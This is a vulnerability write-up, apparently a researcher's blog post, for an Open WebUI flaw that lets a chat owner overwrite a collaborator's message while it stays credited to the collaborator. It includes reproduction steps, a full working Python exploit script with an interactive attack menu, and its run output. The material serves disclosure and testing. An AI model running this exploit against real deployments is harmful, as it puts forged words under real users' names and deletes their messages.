---
title: 'CVE-2026-154692 PoC: Chat owner can rewrite a collaborator''s message under the collaborator''s name via message updates'
description: Step-by-step PoC for CVE-2026-154692 where a chat owner overwrites a collaborator's message while attribution stays with the collaborator.
date: 2026-12-18
last_modified_at: 2026-12-18
categories:
- POC
tags:
- Vulnerability Analysis
- CVE-2026-154692
- Open WebUI
author: Nab6eel
layout: post
icon: /assets/img/posts/poc-w4-message-edit-bypass/openwebui-logo.png
related_cve: CVE-2026-154692
---

### Summary

Open WebUI allows chat owners to overwrite messages originally authored by collaborators in shared chats. The message content is replaced in place without changing the original author's identity. Consequently, an owner can insert arbitrary content into another collaborator's message while the application continues to attribute that content to the collaborator. This violates the integrity and authenticity of collaborative chat history and can make users appear to have written statements they never submitted.

### Details

Open WebUI's collaborative chat functionality allows multiple users to contribute to a shared conversation. The documented editing workflow preserves another collaborator's original contribution and creates a separate contribution for the user making the edit.

However, the message-update API does not enforce this behavior.

The affected endpoint is:

`POST /api/v1/chats/{chat_id}/messages/{message_id}`

The vulnerability involves two implementation issues:

**1. Missing message-author authorization check**

In `backend/open_webui/routers/chats.py`, the `update_chat_message_by_id()` handler checks whether the requesting user owns the chat. However, it does not verify whether the requesting user authored the target message.

As a result, the chat owner can update messages originally submitted by collaborators.

**2. Existing author attribution is preserved during content replacement**

In `backend/open_webui/models/chats.py`, the `upsert_message_to_history()` function merges the supplied update into the existing message:

`messages[message_id] = {**messages[message_id], **message}`

When the API supplies only replacement content, the existing message's `user_id` remains unchanged.

Consequently, the owner can replace a collaborator's original message while retaining the collaborator's identity as the author.

For example, Bob submits `HI JAM`. Jam subsequently replaces the content with `GIFT BY JAM`. The original message is overwritten, but its author remains Bob. The replacement does not appear as a separate contribution under Jam's identity.

This allows chat owners to modify the historical contributions of collaborators without accurately reflecting who performed the modification, contradicting the documented collaborative editing behavior.

### Proof of concept

**Prerequisites**

- Two authenticated Open WebUI accounts:
  - Jam: chat owner.
  - Bob: collaborator.
- A shared chat with Bob granted `read` and `write` access.

**Steps to reproduce**

1. Authenticate as Jam and create a new chat.
2. Enable collaborative sharing using `share_mode: "continue"`.
3. Grant Bob read and write access to the chat.
4. Authenticate as Bob and submit a message containing:

   `HI JAM`

5. Obtain the chat ID and Bob's message ID.
6. Authenticate as Jam.
7. Send the following request:

   **Endpoint:**
   `POST /api/v1/chats/{chat_id}/messages/{message_id}`

   **JSON body:**

   ```json
   {
     "content": "GIFT BY JAM"
   }
   ```

   Include Jam's valid authentication credentials.

8. Observe that the API returns HTTP 200.
9. Retrieve the chat history or open the shared conversation.

**Actual result**

- Bob's original message content is replaced with `GIFT BY JAM`.
- The original message's `user_id` remains Bob's user ID.
- The replacement continues to appear under Bob's identity.
- No separate message is created under Jam's identity.

**Expected result**

The original Bob-authored message should remain unchanged. Jam's edited contribution should be created separately and attributed to Jam, consistent with the documented collaborative editing workflow.

#### POC
```python
#!/usr/bin/env python3
"""
PoC: W4 — Shared-chat message edit permission bypass (owner-only check)

Given two sessions (chat owner + collaborator) as cookies OR user+password,
this script:
  1. resolves each user's id from their own session (GET /api/v1/auths/)
  2. owner shares the chat (share_mode=continue) and grants the collaborator
     'write' (authorized collaborator) and 'read' (required by the injection
     route itself); each grant toggleable: --no-grant-write / --no-grant-read
  3. collaborator inserts a turn into the OWNER's chat via /api/chat/completions
  4. owner overwrites the collaborator's HUMAN message (role=user) — HTTP 200,
     owner's content stored, original author user_id preserved by the upsert
  5. negative control: the collaborator (non-owner) tries the same edit on an
     owner-authored message -> HTTP 401; only chat ownership gates the endpoint
  6. --also-delete: owner deletes the collaborator's message (HTTP 200)

Sources (open-webui backend):
  routers/chats.py:1493-1527  update_chat_message_by_id (ownership-only, line 1510)
  routers/chats.py:1560-1596  delete_chat_message_by_id (same check)
  models/chats.py:1073-1133   upsert merge keeps the message's original user_id
  models/chats.py:1933-1941   shared-chat branch hardcodes 'read' (grant inversion)
  access_grants.py:614-625    has_access is an exact permission match

Usage (each principal accepts a cookie OR email+password — freely mixable):
  python3 poc_w4_message_edit_bypass.py \
      --attacker-cookie "token=eyJ..." --victim-cookie "token=eyJ..."
  python3 poc_w4_message_edit_bypass.py \
      --attacker-user jam@example.com --attacker-pass '...' \
      --victim-user   bob@example.com --victim-pass '...' \
      [--base-url http://192.168.142.201] [--model <id>] \
      [--no-grant-write] [--no-grant-read] [--also-delete] [--keep]

Cookie input accepts a raw JWT, a `token=JWT` pair, or a full `Cookie:` header
string. Flags fall back to ATTACKER_COOKIE/VICTIM_COOKIE (or *_USER/*_PASS)
environment variables.

Exit codes: 0 = vulnerability reproduced, 1 = not reproduced, 2 = setup error.
"""

import argparse
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

G = "\x1b[92m"
R = "\x1b[91m"
Y = "\x1b[93m"
B = "\x1b[94m"
E = "\x1b[0m"

DEFAULT_BASE_URL = os.environ.get("OWUI_BASE_URL", "http://192.168.142.201")


def banner():
    print(f"{B}{'=' * 66}{E}")
    print(f"{B}W4 PoC — chat owner edits/deletes another user's message{E}")
    print(f"{B}{'=' * 66}{E}")


def extract_token(raw: str) -> str:
    """Accept raw JWT, 'token=JWT', or a Cookie: header string."""
    raw = raw.strip()
    if raw.lower().startswith("cookie:"):
        raw = raw.split(":", 1)[1]
    for pair in re.split(r";\s*", raw):
        if "=" in pair:
            k, v = pair.split("=", 1)
            if k.strip().lower() == "token":
                return v.strip().strip('"')
    if "=" not in raw and re.match(r"^[\w\-]+\.[\w\-]+\.[\w\-]*$", raw):
        return raw
    sys.exit(f"{R}Could not extract a 'token' value from cookie input: {raw[:40]}...{E}")


class Session:
    """Authenticated principal: session cookie/token OR email+password."""

    def __init__(self, base_url: str, raw_cookie: str, label: str,
                 host_header: str = None, username: str = None, password: str = None):
        self.base = base_url.rstrip("/")
        self.host = host_header or urllib.parse.urlparse(self.base).netloc
        self.label = label
        if raw_cookie:
            self.token = extract_token(raw_cookie)
            self.auth_source = "session cookie"
        else:
            if not username or not password:
                sys.exit(f"{R}[setup] {label}: supply either a cookie/token or "
                         f"--{label.split('/')[0]}-user + --{label.split('/')[0]}-pass{E}")
            self.token = self._signin(username, password)
            self.auth_source = f"sign-in as {username}"
        self.user_id = None
        self.email = None
        self.name = None
        self._resolve_identity()

    def _signin(self, username, password):
        headers = {
            "Content-Type": "application/json",
            "Accept": "application/json",
            "Host": self.host,
        }
        req = urllib.request.Request(
            f"{self.base}/api/v1/auths/signin",
            data=json.dumps({"email": username, "password": password}).encode(),
            headers=headers, method="POST",
        )
        try:
            with urllib.request.urlopen(req, timeout=60) as r:
                data = json.loads(r.read().decode())
        except urllib.error.HTTPError as e:
            raw = e.read().decode()
            sys.exit(f"{R}[setup] {self.label}: sign-in failed (HTTP {e.code}): {raw[:200]}{E}")
        token = data.get("token")
        if not token:
            sys.exit(f"{R}[setup] {self.label}: no token in sign-in response: {str(data)[:200]}{E}")
        return token

    def _call(self, path, payload=None, method=None):
        headers = {
            "Content-Type": "application/json",
            "Accept": "application/json",
            "Cookie": f"token={self.token}",
            "Authorization": f"Bearer {self.token}",
            "Host": self.host,
        }
        data = json.dumps(payload).encode() if payload is not None else None
        req = urllib.request.Request(
            f"{self.base}{path}", data=data, headers=headers,
            method=method or ("POST" if data is not None else "GET"),
        )
        try:
            with urllib.request.urlopen(req, timeout=60) as r:
                raw = r.read().decode()
                try:
                    return r.status, json.loads(raw)
                except ValueError:
                    return r.status, {"raw": raw[:400]}
        except urllib.error.HTTPError as e:
            raw = e.read().decode()
            try:
                return e.code, json.loads(raw)
            except ValueError:
                return e.code, {"raw": raw[:400]}
        except Exception as e:
            return 0, {"raw": str(e)}

    def _resolve_identity(self):
        code, body = self._call("/api/v1/auths/")
        if code != 200 or not body.get("id"):
            detail = body.get("detail") or body.get("raw") or body
            sys.exit(
                f"{R}[setup] {self.label}: cannot resolve session identity "
                f"(HTTP {code}): {detail}{E}"
            )
        self.user_id = body["id"]
        self.email = body.get("email")
        self.name = body.get("name")

    def get(self, path):
        return self._call(path)

    def post(self, path, payload):
        return self._call(path, payload, "POST")

    def delete(self, path):
        return self._call(path, None, "DELETE")


def pick_model(session: Session, requested: str | None):
    if requested:
        return requested
    code, body = session.get("/api/v1/models")
    models = body.get("data", []) if isinstance(body, dict) else body
    return models[0]["id"] if code == 200 and models else None


def history_messages(chat_resp):
    return ((chat_resp.get("chat") or {}).get("history") or {}).get("messages") or {}


def inventory(messages, target_id=None, target_label=None):
    print("      chat inventory (id / role / author / content):")
    for mid, m in messages.items():
        mark = f" << {target_label}" if mid == target_id and target_label else ""
        print(f"        {mid[:12]}…  role={m.get('role')}  author={m.get('user_id')}  "
              f"content={(m.get('content') or '')[:60]!r}{mark}")


def _resolve_principal(cookie, user, password, label):
    if cookie:
        if user or password:
            print(f"{Y}[setup] {label}: cookie/token given, ignoring credentials{E}")
        return cookie, None, None
    return None, user, password


def owner_label(owner, victim, uid):
    if uid == owner.user_id:
        return f"OWNER({owner.email})"
    if uid == victim.user_id:
        return f"COLLAB({victim.email})"
    return uid or "unknown"


def rows_from_chat(messages, owner, victim):
    return [(mid, m.get("role"), owner_label(owner, victim, m.get("user_id")),
             (m.get("content") or "")[:60]) for mid, m in messages.items()]


def show_rows(rows, numbered=False):
    for i, (mid, role, author, content) in enumerate(rows, 1):
        no = f"{i}] " if numbered else "   "
        print(f"      {no}{mid[:12]}…  role={role}  author={author}  content={content!r}")


def select_from_rows(rows, prompt):
    try:
        pick = input(f"{Y}      {prompt}{E} ").strip()
    except (EOFError, KeyboardInterrupt):
        return None
    if pick.isdigit():
        i = int(pick)
        if 1 <= i <= len(rows):
            return rows[i - 1][0]
    for mid, *_ in rows:
        if mid.startswith(pick):
            return mid
    return None


def setup_chat(owner, victim, args):
    perms = (["write"] if args.grant_write else []) + (["read"] if args.grant_read else [])
    if not perms:
        print(f"{R}      at least one of --grant-write/--grant-read must stay on{E}")
        return None
    title = f"w4-term-{uuid.uuid4().hex[:8]}"
    code, chat = owner.post("/api/v1/chats/new",
                            {"title": title, "chat": {"history": {"messages": {}}}})
    if code != 200 or not chat.get("id"):
        print(f"{R}      chat create failed: HTTP {code} {chat}{E}")
        return None
    cid = chat["id"]
    code, _ = owner.post(f"/api/v1/chats/{cid}/share", {"share_mode": "continue"})
    grants = [{"principal_type": "user", "principal_id": victim.user_id,
               "permission": p} for p in perms]
    code, _ = owner.post(f"/api/v1/chats/shared/{cid}/access/update", {
        "access_grants": grants, "share_mode": "continue"})
    if code != 200:
        print(f"{R}      share/grant failed: HTTP {code}{E}")
        return None
    print(f"      chat '{title}' created {cid}")
    print(f"      shared (continue) + grants {perms} to collaborator  HTTP {code}")
    vhost, direct = chat_url(cid, args)
    print(f"      open in browser: {vhost}   (also: {direct})")
    return cid


def chat_url(chat_id, args):
    scheme = urllib.parse.urlparse(args.base_url).scheme or "http"
    vhost = f"{scheme}://{args.host_header}/c/{chat_id}"
    direct = f"{args.base_url}/c/{chat_id}"
    return vhost, direct


def send_turn(session, chat_id, model, content, parent_id=None):
    """Insert a turn that continues the existing thread.

    parent_id must point at the previous turn's current message (usually the
    last assistant reply), exactly like the UI does; leaving it None spawns a
    second root thread which is the workflow bug the UI exposes.
    """
    user_msg_id, asst_msg_id = str(uuid.uuid4()), str(uuid.uuid4())
    code, resp = session.post("/api/chat/completions", {
        "model": model,
        "messages": [{"role": "user", "content": content}],
        "chat_id": chat_id,
        "parent_id": parent_id,
        "user_message": {"id": user_msg_id, "parentId": parent_id,
                         "content": content, "models": [model]},
        "message_ids": [{"model_id": model, "message_id": asst_msg_id}],
    })
    return code, user_msg_id, resp


def current_thread_id(session, chat_id):
    """The id the next user message should be chained to (history currentId)."""
    code, chat = session.get(f"/api/v1/chats/{chat_id}")
    if code != 200:
        return None
    history = (chat.get("chat") or {}).get("history") or {}
    return history.get("currentId")


def overwrite_message(session, chat_id, mid, new_content):
    return session.post(f"/api/v1/chats/{chat_id}/messages/{mid}", {"content": new_content})


def fresh_messages(session, chat_id):
    code, chat = session.get(f"/api/v1/chats/{chat_id}")
    return history_messages(chat) if code == 200 else {}


def terminal_loop(owner, victim, args):
    chat_id, model = None, None
    try:
        while True:
            state = [("1", "setup: create chat + share + grants"),
                     ("2", "chat inventory"),
                     ("3", "send a message (owner or collaborator)"),
                     ("4", "overwrite a message (pick from inventory)"),
                     ("5", "overwrite collaborator's latest message (quick attack)"),
                     ("6", "delete a message (pick from inventory)"),
                     ("7", "negative control: collaborator edits owner's message"),
                     ("8", "delete chat (cleanup)"),
                     ("9", "print chat URL"),
                     ("0", "quit")]
            print(f"\n{B}[MENU]{E}")
            for k, d in state:
                print(f"  {k}) {d}")
            sel = input("option: ").strip()
            if sel == "0":
                break
            if sel == "1":
                chat_id = setup_chat(owner, victim, args)
                if chat_id:
                    model = pick_model(victim, args.model)
                    print(f"      using model: {model}")
            elif sel == "2":
                show_rows(rows_from_chat(fresh_messages(owner, chat_id), owner, victim))
            elif sel == "3":
                if not chat_id:
                    print(f"{R}      no chat yet — run option 1{E}")
                    continue
                letter = input("      as: 1) owner  2) collaborator  [1] ").strip() or "1"
                session = owner if letter == "1" else victim
                content = input("      message text: ").strip()
                if not content:
                    continue
                parent_id = current_thread_id(owner, chat_id)
                print(f"      linked to parent: {parent_id[:12] + '…' if parent_id else 'None (first message starts the thread)'}")
                code, user_msg_id, _resp = send_turn(session, chat_id, model, content, parent_id)
                print(f"      {session.email} sent message {user_msg_id[:12]}…  HTTP {code}")
                show_rows(rows_from_chat(fresh_messages(owner, chat_id), owner, victim))
            elif sel == "4":
                if not chat_id:
                    print(f"{R}      no chat yet — run option 1{E}")
                    continue
                rows = rows_from_chat(fresh_messages(owner, chat_id), owner, victim)
                if not rows:
                    print("      chat is empty")
                    continue
                show_rows(rows, numbered=True)
                mid = select_from_rows(rows, "overwrite which # (or id prefix)?")
                if not mid:
                    print("      nothing selected")
                    continue
                new_content = input("      new content (owner's words): ").strip()
                if not new_content:
                    continue
                code, _ = overwrite_message(owner, chat_id, mid, new_content)
                print(f"      overwrite {mid[:12]}…  HTTP {code}")
                fresh = fresh_messages(owner, chat_id).get(mid, {})
                who = owner_label(owner, victim, fresh.get("user_id"))
                print(f"      now: role={fresh.get('role')} author={fresh.get('user_id')} "
                      f"({who})")
                print(f"      content={fresh.get('content')!r}")
            elif sel == "5":
                if not chat_id:
                    print(f"{R}      no chat yet — run option 1{E}")
                    continue
                msgs = fresh_messages(owner, chat_id)
                mine = [(mid, m) for mid, m in msgs.items()
                        if m.get("user_id") == victim.user_id and m.get("role") == "user"]
                if not mine:
                    print("      no collaborator (role=user) message yet")
                    continue
                mid, latest = max(mine, key=lambda kv: kv[1].get("timestamp") or 0)
                new_content = input("      new content (default 'TAMPERED by owner'): ").strip() or "TAMPERED by owner"
                code, _ = overwrite_message(owner, chat_id, mid, new_content)
                now = fresh_messages(owner, chat_id).get(mid, {})
                print(f"      overwrote latest collaborator message {mid[:12]}…  HTTP {code}")
                print(f"      was: {latest.get('content')!r}")
                print(f"      now: {now.get('content')!r}  author still "
                      f"{owner_label(owner, victim, now.get('user_id'))}: "
                      f"{now.get('user_id') == victim.user_id}")
            elif sel == "6":
                if not chat_id:
                    print(f"{R}      no chat yet — run option 1{E}")
                    continue
                rows = rows_from_chat(fresh_messages(owner, chat_id), owner, victim)
                show_rows(rows, numbered=True)
                mid = select_from_rows(rows, "delete which # (or id prefix)?")
                if not mid:
                    print("      nothing selected")
                    continue
                code, _ = owner.delete(f"/api/v1/chats/{chat_id}/messages/{mid}")
                print(f"      delete {mid[:12]}…  HTTP {code}  removed={mid not in fresh_messages(owner, chat_id)}")
            elif sel == "7":
                if not chat_id:
                    print(f"{R}      no chat yet — run option 1{E}")
                    continue
                msgs = fresh_messages(owner, chat_id)
                owner_msgs = [(mid, m) for mid, m in msgs.items()
                              if m.get("user_id") == owner.user_id and m.get("role") == "user"]
                if not owner_msgs:
                    print("      owner has no role=user message yet — send one via option 3 (as 1)")
                    continue
                mid, _ = owner_msgs[-1]
                code, _ = victim.post(f"/api/v1/chats/{chat_id}/messages/{mid}",
                                      {"content": "collaborator tries"})
                status = ("refused — the ONLY gate is chat ownership"
                          if code in (401, 403) else f"NOT refused ({code})")
                print(f"      collaborator edits owner's message {mid[:12]}…  HTTP {code}  -> {status}")
            elif sel == "9":
                if not chat_id:
                    print(f"{R}      no chat yet — run option 1{E}")
                    continue
                vhost, direct = chat_url(chat_id, args)
                print(f"      open in browser (vhost): {vhost}")
                print(f"      open in browser (direct): {direct}")
                print(f"      owner view:              {vhost}   (as {owner.email})")
                print(f"      collaborator view:       {vhost}   (as {victim.email}, shared)")
            elif sel == "8":
                if chat_id:
                    code, _ = owner.delete(f"/api/v1/chats/{chat_id}")
                    print(f"      chat {chat_id} deleted  HTTP {code}")
                    chat_id = None
                else:
                    print("      no chat to delete")
            else:
                print(f"{Y}      unknown option{E}")
        if chat_id and not args.keep:
            ans = (input("\ndelete the PoC chat on exit? [Y/n] ").strip() or "y").lower()
            if ans == "y":
                code, _ = owner.delete(f"/api/v1/chats/{chat_id}")
                print(f"[cleanup] chat {chat_id} deleted  HTTP {code}")
    except (EOFError, KeyboardInterrupt):
        if chat_id and not args.keep:
            code, _ = owner.delete(f"/api/v1/chats/{chat_id}")
            print(f"\n[cleanup] chat {chat_id} deleted  HTTP {code}")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--attacker-cookie", default=os.environ.get("ATTACKER_COOKIE"),
                    help="chat OWNER's session token / cookie (or use --attacker-user + --attacker-pass)")
    ap.add_argument("--attacker-user", default=os.environ.get("ATTACKER_USER"),
                    help="chat OWNER's email/username (instead of a cookie)")
    ap.add_argument("--attacker-pass", default=os.environ.get("ATTACKER_PASS"))
    ap.add_argument("--victim-cookie", default=os.environ.get("VICTIM_COOKIE"),
                    help="collaborator's session token / cookie (or use --victim-user + --victim-pass)")
    ap.add_argument("--victim-user", default=os.environ.get("VICTIM_USER"))
    ap.add_argument("--victim-pass", default=os.environ.get("VICTIM_PASS"))
    ap.add_argument("--base-url", default=DEFAULT_BASE_URL)
    ap.add_argument("--host-header", default=os.environ.get("OWUI_HOST_HEADER", "chat.openwebui.local"),
                    help="Host header for the target vhost (only needed when the base URL "
                         "doesn't itself route to the WebUI vhost)")
    ap.add_argument("--model", default=None, help="model id (default: first from victim's /api/v1/models)")
    ap.add_argument("--victim-text", default=None, help="content the victim sends")
    ap.add_argument("--attacker-text", default=None, help="content the owner injects via edit")
    ap.add_argument("--grant-write", dest="grant_write", action=argparse.BooleanOptionalAction,
                    default=True, help="give victim a 'write' grant (authorized collaborator) — default on")
    ap.add_argument("--grant-read", dest="grant_read", action=argparse.BooleanOptionalAction,
                    default=True, help="give victim a 'read' grant (required by the injection route itself, "
                                       "models/chats.py:1938) — default on")
    ap.add_argument("--also-delete", action="store_true",
                    help="after the edit, have the owner DELETE the victim's message as well")
    ap.add_argument("--keep", action="store_true", help="do not delete the PoC chat afterwards")
    ap.add_argument("--terminal", action="store_true",
                    help="interactive terminal mode: numbered menu to create/share chat, send jams "
                         "and bobs messages, overwrite the previous bob message, delete, negative "
                         "control — everything driven from stdin")
    args = ap.parse_args()

    att_cookie, att_user, att_pass = _resolve_principal(
        args.attacker_cookie, args.attacker_user, args.attacker_pass, "attacker")
    vic_cookie, vic_user, vic_pass = _resolve_principal(
        args.victim_cookie, args.victim_user, args.victim_pass, "victim")
    if not (att_cookie or att_user) or not (vic_cookie or vic_user):
        sys.exit(f"{R}[setup] supply each principal as a cookie/token "
                 f"OR as --*-user + --*-pass{E}")

    banner()
    owner = Session(args.base_url, att_cookie, "attacker/owner",
                    args.host_header, att_user, att_pass)
    victim = Session(args.base_url, vic_cookie, "victim/collaborator",
                     args.host_header, vic_user, vic_pass)

    if owner.user_id == victim.user_id:
        sys.exit(f"{R}[setup] the two sessions belong to the same user ({owner.user_id}); "
                 f"need two distinct users{E}")

    print(f"owner  = {owner.email}  id={owner.user_id}   (via {owner.auth_source})")
    print(f"victim = {victim.email}  id={victim.user_id}   (via {victim.auth_source})")

    if args.terminal:
        return terminal_loop(owner, victim, args)

    chat_id = None
    try:
        # [1/7] owner creates the chat, seeding one owner-authored message
        title = f"w4-poc-{uuid.uuid4().hex[:8]}"
        owner_msg_id = str(uuid.uuid4())
        seed_msg = {
            "id": owner_msg_id,
            "parentId": None,
            "childrenIds": [],
            "role": "user",
            "content": f"jam's message {uuid.uuid4().hex[:8]}",
            "timestamp": int(time.time()),
            "user_id": owner.user_id,
            "user": {"id": owner.user_id, "name": owner.name},
        }
        code, chat = owner.post("/api/v1/chats/new", {
            "title": title,
            "chat": {"history": {"currentId": owner_msg_id, "messages": {owner_msg_id: seed_msg}}},
        })
        if code != 200 or not chat.get("id"):
            print(f"{R}[setup] chat create failed: HTTP {code} {chat}{E}")
            return 2
        chat_id = chat["id"]
        print(f"\n[1/7] owner created chat '{title}' (seed msg {owner_msg_id[:12]}… present)  id={chat_id}")

        # [2/7] share + grants
        code, _ = owner.post(f"/api/v1/chats/{chat_id}/share", {"share_mode": "continue"})
        if code != 200:
            print(f"{R}[setup] share failed: HTTP {code}{E}")
            return 2
        perms = (["write"] if args.grant_write else []) + (["read"] if args.grant_read else [])
        if not perms:
            sys.exit(f"{R}[setup] at least one of --grant-write/--grant-read must stay on{E}")
        grants = [{"principal_type": "user", "principal_id": victim.user_id,
                   "permission": p} for p in perms]
        code, _ = owner.post(f"/api/v1/chats/shared/{chat_id}/access/update", {
            "access_grants": grants,
            "share_mode": "continue",
        })
        print(f"[2/7] shared (continue) + grants to victim: {perms}         HTTP {code}")
        if code != 200:
            return 2

        # [3/7] victim inserts a turn into the OWNER's chat
        model = pick_model(victim, args.model)
        if not model:
            print(f"{R}[setup] no model visible to victim; pass --model{E}")
            return 2
        victim_text = args.victim_text or f"victim original message {uuid.uuid4().hex[:8]}"
        user_msg_id = str(uuid.uuid4())
        asst_msg_id = str(uuid.uuid4())
        code, resp = victim.post("/api/chat/completions", {
            "model": model,
            "messages": [{"role": "user", "content": victim_text}],
            "chat_id": chat_id,
            "user_message": {"id": user_msg_id, "parentId": None,
                             "content": victim_text, "models": [model]},
            "message_ids": [{"model_id": model, "message_id": asst_msg_id}],
        })
        print(f"[3/7] victim sent a turn into owner's chat (model={model})  HTTP {code}")
        if code != 200:
            print(f"      completion body: {json.dumps(resp)[:300]}")
            if code == 404 and not args.grant_read:
                print(f"      NOTE: without a 'read' grant the turn-insertion check rejects the victim — "
                      f"get_accessible_chat_by_id hardcodes 'read' (models/chats.py:1938) and "
                      f"has_access is an exact match (access_grants.py:619): write does NOT imply read.")
            return 2

        code, chat = owner.get(f"/api/v1/chats/{chat_id}")
        msgs = history_messages(chat)
        inventory(msgs, user_msg_id, "TARGET (victim's human message)")

        msg = msgs.get(user_msg_id, {})
        pre_author = msg.get("user_id")
        pre_role = msg.get("role")
        pre_content = msg.get("content")
        inserted = (code == 200 and pre_author == victim.user_id
                    and victim_text in (pre_content or ""))
        print(f"      target is victim's HUMAN message (role=user): {pre_role == 'user'} — "
              f"AI/assistant reply {asst_msg_id[:12]}… is never touched")
        print(f"      message {user_msg_id[:12]}… in owner's chat: "
              f"author={pre_author} content={pre_content!r}"
              f"  -> {'OK' if inserted else R + 'NOT FOUND' + E}")
        if pre_role != "user":
            print(f"{R}      refusing: resolved target is not the victim's human message{E}")
            return 2

        # [4/7] owner overwrites the victim's human message
        attack_text = args.attacker_text or f"TAMPERED by owner {uuid.uuid4().hex[:8]}"
        code, resp = owner.post(f"/api/v1/chats/{chat_id}/messages/{user_msg_id}",
                                {"content": attack_text})
        print(f"[4/7] owner overwrites victim's message (role=user)     "
              f"POST …/messages/{user_msg_id[:12]}…  HTTP {code}")
        if code != 200:
            print(f"{G}      edit refused (HTTP {code}) — behaviour appears patched{E}")
            return 1

        # [5/7] verify tampering + preserved attribution
        code, chat = owner.get(f"/api/v1/chats/{chat_id}")
        msgs_after = history_messages(chat)
        inventory(msgs_after, user_msg_id, "OVERWRITTEN (author unchanged)")
        msg = msgs_after.get(user_msg_id, {})
        post_author = msg.get("user_id")
        post_content = msg.get("content")
        edited = attack_text in (post_content or "")
        preserved = post_author == victim.user_id
        print(f"[5/7] after edit: author={post_author} (victim={victim.user_id}) "
              f"content={post_content!r}")
        print(f"      owner content stored: {edited}   original author preserved: {preserved}")

        if args.also_delete:
            code, _ = owner.delete(f"/api/v1/chats/{chat_id}/messages/{user_msg_id}")
            code_chat, chat = owner.get(f"/api/v1/chats/{chat_id}")
            gone = code_chat == 200 and user_msg_id not in history_messages(chat)
            print(f"      owner DELETE victim's message           HTTP {code}  removed={gone}")

        # [6/7] negative control: victim (granted, non-owner) edits owner's msg
        code_nc, _ = victim.post(f"/api/v1/chats/{chat_id}/messages/{owner_msg_id}",
                                 {"content": "victim tries the same thing"})
        print(f"[6/7] negative control: victim (granted, NON-owner) edits owner's msg "
              f"{owner_msg_id[:12]}…   HTTP {code_nc}")
        if code_nc in (401, 403):
            print(f"      refused, as expected — the ONLY gate is chat ownership "
                  f"(routers/chats.py:1510)")
        else:
            print(f"{Y}      NOTE: non-owner was NOT refused (HTTP {code_nc}){E}")

        # verdict
        print(f"\n{'-' * 66}")
        if not (edited and preserved):
            print(f"{G}NOT REPRODUCED: edit did not tamper with attribution/content as expected{E}")
            return 1

        print(f"{R}VULN CONFIRMED (W4): owner overwrote/deleted collaborator's ({perms}) "
              f"message, author user_id preserved "
              f"(routers/chats.py:1510, models/chats.py:1073-1133){E}")
        return 0
    finally:
        if chat_id and not args.keep:
            code, _ = owner.delete(f"/api/v1/chats/{chat_id}")
            print(f"\n[cleanup] owner deleted PoC chat {chat_id}  HTTP {code}")


if __name__ == "__main__":
    try:
        sys.exit(main())
    except SystemExit:
        raise
    except Exception as e:
        print(f"{R}*** PoC error: {e}{E}")
        sys.exit(2)

```


#### Output 
```text
$ python3 /home/kali/poc_w4_message_edit_bypass.py \
  --attacker-user "jam@jam.com" --attacker-pass "<>" \
  --victim-user "bob@bob.com" --victim-pass "<>" \
  --terminal


==================================================================
W4 PoC — chat owner edits another user's message
==================================================================
owner  = jam@jam.com  id=455c12c8-9f6b-4907-bda1-7edf197e0432   (via sign-in as jam@jam.com)
victim = bob@bob.com  id=9074d432-7542-42c0-b419-bb3af5d7baa1   (via sign-in as bob@bob.com)

[MENU]
  1) setup: create chat + share + grants
  2) chat inventory
  3) send a message (owner or collaborator)
  4) overwrite a message (pick from inventory)
  5) overwrite collaborator's latest message (quick attack)
  6) delete a message (pick from inventory)
  7) negative control: collaborator edits owner's message
  8) delete chat (cleanup)
  9) print chat URL
  0) quit
option: 1
      chat 'w4-term-d872641d' created 9a3ecf04-d525-4e9c-bb8d-9cb0af20eed4
      shared (continue) + grants ['write', 'read'] to collaborator  HTTP 200
      open in browser: http://chat.openwebui.local/c/9a3ecf04-d525-4e9c-bb8d-9cb0af20eed4   (also: http://192.168.142.201/c/9a3ecf04-d525-4e9c-bb8d-9cb0af20eed4)
      using model: credence-v5

[MENU]
  1) setup: create chat + share + grants
  2) chat inventory
  3) send a message (owner or collaborator)
  4) overwrite a message (pick from inventory)
  5) overwrite collaborator's latest message (quick attack)
  6) delete a message (pick from inventory)
  7) negative control: collaborator edits owner's message
  8) delete chat (cleanup)
  9) print chat URL
  0) quit
option: 2

[MENU]
  1) setup: create chat + share + grants
  2) chat inventory
  3) send a message (owner or collaborator)
  4) overwrite a message (pick from inventory)
  5) overwrite collaborator's latest message (quick attack)
  6) delete a message (pick from inventory)
  7) negative control: collaborator edits owner's message
  8) delete chat (cleanup)
  9) print chat URL
  0) quit
option: 3
      as: 1) owner  2) collaborator  [1] 2
      message text: HI JAM
      linked to parent: None (first message starts the thread)
      bob@bob.com sent message 61c908f6-fc9…  HTTP 200
         61c908f6-fc9…  role=user  author=COLLAB(bob@bob.com)  content='HI JAM'
         95cd0e94-cff…  role=assistant  author=COLLAB(bob@bob.com)  content='**AUTH ERROR**'

[MENU]
  1) setup: create chat + share + grants
  2) chat inventory
  3) send a message (owner or collaborator)
  4) overwrite a message (pick from inventory)
  5) overwrite collaborator's latest message (quick attack)
  6) delete a message (pick from inventory)
  7) negative control: collaborator edits owner's message
  8) delete chat (cleanup)
  9) print chat URL
  0) quit
option: 5
      new content (default 'TAMPERED by owner'): GIFT BY JAM
      overwrote latest collaborator message 61c908f6-fc9…  HTTP 200
      was: 'HI JAM'
      now: 'GIFT BY JAM'  author still COLLAB(bob@bob.com): True

[MENU]
  1) setup: create chat + share + grants
  2) chat inventory
  3) send a message (owner or collaborator)
  4) overwrite a message (pick from inventory)
  5) overwrite collaborator's latest message (quick attack)
  6) delete a message (pick from inventory)
  7) negative control: collaborator edits owner's message
  8) delete chat (cleanup)
  9) print chat URL
  0) quit

```
#### Screen-Shots

1. BOB's Write a MSG on JAM's Shared Chat
 
![BOB's Write a MSG on JAM's Shared Chat](/assets/img/posts/poc-w4-message-edit-bypass/w4-01.png)

2. JAM sees BOB's MSG

![JAM sees BOB's MSG](/assets/img/posts/poc-w4-message-edit-bypass/w4-02.png)

3. JAM Overrights BOB's MSG

![JAM Overrights BOB's MSG](/assets/img/posts/poc-w4-message-edit-bypass/w4-03.png)

#### Identified

| Behavior | Documentation | Poc test |
|---|---|---|
| Jam edits Bob's message | New message/copy | Original message overwritten |
| Original Bob message | Preserved | Modified |
| Attribution | Jam for new contribution | Bob's `user_id` preserved |
| New message under Jam | Expected | Not created |
